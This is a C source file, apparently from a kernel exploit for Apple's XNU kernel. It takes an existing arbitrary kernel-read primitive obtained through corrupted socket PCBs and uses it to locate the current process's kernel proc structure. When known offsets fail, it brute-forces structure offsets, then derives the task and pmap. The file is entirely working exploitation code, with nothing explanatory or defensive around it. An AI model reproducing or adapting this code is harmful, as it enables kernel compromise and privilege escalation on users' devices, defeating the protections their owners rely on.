#include "kmem.h"

#include "krw.h"
#include <unistd.h>

#define KERN_PTR_VALID(x) ((x) >= 0xFFFFFE0000000000ULL && (x) != 0xFFFFFFFFFFFFFFFFULL)

static uint64_t try_find_proc_safe(uint64_t socket_addr, uint64_t so_bg_off,
                                   uint64_t tro_off, uint64_t tro_proc_off) {
    uint64_t thread;
    if (!early_kread64_safe(socket_addr + so_bg_off, &thread)) return 0;
    if (!KERN_PTR_VALID(thread)) return 0;

    uint64_t thread_ro;
    if (!early_kread64_safe(thread + tro_off, &thread_ro)) return 0;
    if (!KERN_PTR_VALID(thread_ro)) return 0;

    uint64_t proc;
    if (!early_kread64_safe(thread_ro + tro_proc_off, &proc)) return 0;
    if (!KERN_PTR_VALID(proc)) return 0;

    static const uint64_t pid_offsets[] = { 0x60, 0x68 };
    for (size_t i = 0; i < sizeof(pid_offsets) / sizeof(pid_offsets[0]); i++) {
        uint64_t pid_val;
        if (!early_kread64_safe(proc + pid_offsets[i], &pid_val)) continue;
        pid_t kpid = (pid_t)(pid_val & 0xFFFFFFFF);
        if (kpid == getpid()) return proc;
    }

    return 0;
}

static void dump_socket_region(uint64_t socket_addr) {
    LOG("socket struct dump around so_background_thread region:");
    for (uint64_t off = 0x240; off <= 0x2c0; off += 8) {
        uint64_t val;
        if (early_kread64_safe(socket_addr + off, &val)) {
            LOG("  +0x%llx: 0x%llx%s", off, val,
                KERN_PTR_VALID(val) ? " (kptr)" : "");
        }
    }
}

static uint64_t check_proc_for_pid(uint64_t candidate, pid_t pid) {
    if (!KERN_PTR_VALID(candidate)) return 0;
    static const uint64_t pid_offsets[] = { 0x60, 0x68 };
    for (size_t i = 0; i < sizeof(pid_offsets) / sizeof(pid_offsets[0]); i++) {
        uint64_t pid_val;
        if (!early_kread64_safe(candidate + pid_offsets[i], &pid_val)) continue;
        pid_t kpid = (pid_t)(pid_val & 0xFFFFFFFF);
        if (kpid == pid) {
            LOG("found proc via pid check at +0x%llx -> 0x%llx", pid_offsets[i], candidate);
            return candidate;
        }
    }
    return 0;
}

static uint64_t find_proc_by_pcb_scan(uint64_t pcb_addr) {
    pid_t ourpid = getpid();
    LOG("pcb scan fallback: pcb=0x%llx pid=%d", pcb_addr, ourpid);

    for (uint32_t off = 0; off < 0x200; off += 8) {
        uint64_t candidate;
        if (!early_kread64_safe(pcb_addr + off, &candidate)) continue;
        if (!KERN_PTR_VALID(candidate)) continue;
        uint64_t proc = check_proc_for_pid(candidate, ourpid);
        if (proc) {
            LOG("found self proc via pcb+0x%x", off);
            return proc;
        }
    }

    uint64_t sock = 0;
    for (uint32_t sock_off = 0x10; sock_off <= 0x50; sock_off += 0x08) {
        uint64_t candidate;
        if (!early_kread64_safe(pcb_addr + sock_off, &candidate)) continue;
        if (!KERN_PTR_VALID(candidate)) continue;

        for (uint32_t bp = 0; bp <= 0x30; bp += 0x08) {
            uint64_t backptr;
            if (!early_kread64_safe(candidate + bp, &backptr)) continue;
            if (backptr == pcb_addr) {
                sock = candidate;
                LOG("socket found via pcb+0x%x = 0x%llx (backptr at +0x%x)", sock_off, sock, bp);
                break;
            }
        }
        if (sock) break;
    }

    if (!KERN_PTR_VALID(sock)) {
        uint64_t fallback;
        if (early_kread64_safe(pcb_addr + 0x40, &fallback) && KERN_PTR_VALID(fallback)) {
            sock = fallback;
            LOG("socket via fixed pcb+0x40 = 0x%llx", sock);
        }
    }

    if (!KERN_PTR_VALID(sock)) return 0;

    for (uint32_t off = 0; off < 0x300; off += 8) {
        uint64_t candidate;
        if (!early_kread64_safe(sock + off, &candidate)) continue;
        if (!KERN_PTR_VALID(candidate)) continue;
        uint64_t proc = check_proc_for_pid(candidate, ourpid);
        if (proc) {
            LOG("found self proc via sock+0x%x", off);
            return proc;
        }
    }

    for (uint32_t off = 0; off < 0x300; off += 8) {
        uint64_t pointer;
        if (!early_kread64_safe(sock + off, &pointer)) continue;
        if (!KERN_PTR_VALID(pointer)) continue;

        for (uint32_t inner = 0; inner < 0x100; inner += 8) {
            uint64_t candidate;
            if (!early_kread64_safe(pointer + inner, &candidate)) continue;
            if (!KERN_PTR_VALID(candidate)) continue;
            uint64_t proc = check_proc_for_pid(candidate, ourpid);
            if (proc) {
                LOG("found self proc via sock+0x%x->+0x%x", off, inner);
                return proc;
            }
        }
    }

    return 0;
}

static uint64_t scan_offsets_for_proc(uint64_t socket_addr) {
    static const uint64_t tro_candidates[] = {
        0x340, 0x348, 0x350, 0x358, 0x360, 0x368, 0x370,
        0x378, 0x380, 0x388, 0x390, 0x398, 0x3a0,
        0x3a8, 0x3b0, 0x3b8, 0x3c0, 0x3c8, 0x3d0,
    };

    static const uint64_t sobg_candidates[] = {
        0x2b0, 0x2a8, 0x2a0, 0x298, 0x290, 0x288,
        0x2b8, 0x2c0, 0x2c8, 0x2d0,
        0x280, 0x278, 0x270, 0x268, 0x260, 0x258, 0x250, 0x248,
    };

    static const uint64_t tro_proc_candidates[] = { 0x18, 0x10 };

    for (size_t p = 0; p < sizeof(tro_proc_candidates) / sizeof(tro_proc_candidates[0]); p++) {
        uint64_t tro_proc = tro_proc_candidates[p];
        for (size_t s = 0; s < sizeof(sobg_candidates) / sizeof(sobg_candidates[0]); s++) {
            uint64_t thread;
            if (!early_kread64_safe(socket_addr + sobg_candidates[s], &thread)) continue;
            if (!KERN_PTR_VALID(thread)) continue;

            for (size_t t = 0; t < sizeof(tro_candidates) / sizeof(tro_candidates[0]); t++) {
                uint64_t proc = try_find_proc_safe(socket_addr, sobg_candidates[s],
                                                   tro_candidates[t], tro_proc);
                if (proc) {
                    LOG("found offsets: so_background_thread=0x%llx thread_t_ro=0x%llx thread_ro_proc=0x%llx",
                        sobg_candidates[s], tro_candidates[t], tro_proc);
                    g_ctx.offsets.socket_so_background_thread = sobg_candidates[s];
                    g_ctx.offsets.thread_t_ro = tro_candidates[t];
                    g_ctx.offsets.thread_ro_proc = tro_proc;
                    return proc;
                }
            }
        }
    }
    return 0;
}

uint64_t find_self_proc(void) {
    uint64_t rw_socket_addr = early_kread64(
        g_ctx.rw_socket_pcb + g_ctx.offsets.inpcb_inp_socket);
    if (KERN_PTR_VALID(rw_socket_addr)) {
        LOG("trying rw_socket_addr: %#llx", rw_socket_addr);
        uint64_t proc = try_find_proc_safe(rw_socket_addr,
                                           g_ctx.offsets.socket_so_background_thread,
                                           g_ctx.offsets.thread_t_ro,
                                           g_ctx.offsets.thread_ro_proc);
        if (proc) return proc;

        LOG("configured offsets failed on rw_socket, scanning...");
        dump_socket_region(rw_socket_addr);
        proc = scan_offsets_for_proc(rw_socket_addr);
        if (proc) return proc;
    } else {
        LOG("rw_socket_addr invalid: %#llx", rw_socket_addr);
    }

    uint64_t control_socket_addr = early_kread64(
        g_ctx.control_socket_pcb + g_ctx.offsets.inpcb_inp_socket);
    if (KERN_PTR_VALID(control_socket_addr)) {
        LOG("trying control_socket_addr: %#llx", control_socket_addr);
        uint64_t proc = try_find_proc_safe(control_socket_addr,
                                           g_ctx.offsets.socket_so_background_thread,
                                           g_ctx.offsets.thread_t_ro,
                                           g_ctx.offsets.thread_ro_proc);
        if (proc) return proc;

        LOG("configured offsets failed on control_socket, scanning...");
        proc = scan_offsets_for_proc(control_socket_addr);
        if (proc) return proc;
    } else {
        LOG("control_socket_addr also invalid: %#llx", control_socket_addr);
    }

    LOG("find_self_proc: structured scan failed, trying pcb buffer scan...");
    uint64_t proc = find_proc_by_pcb_scan(g_ctx.rw_socket_pcb);
    if (proc) return proc;
    proc = find_proc_by_pcb_scan(g_ctx.control_socket_pcb);
    if (proc) return proc;

    LOG_ERR("find_self_proc: all methods exhausted");
    return 0;
}

uint64_t task_from_proc(uint64_t proc) {
    uint64_t proc_ro = early_kread64(proc + g_ctx.offsets.proc_p_ro);
    uint64_t task = early_kread64(proc_ro + g_ctx.offsets.proc_ro_task);
    return task;
}

uint64_t pmap_from_task(uint64_t task) {
    uint64_t task_map = early_kread64(task + g_ctx.offsets.task_map);
    uint64_t pmap = early_kread64(task_map + 0x40);
    return pmap;
}
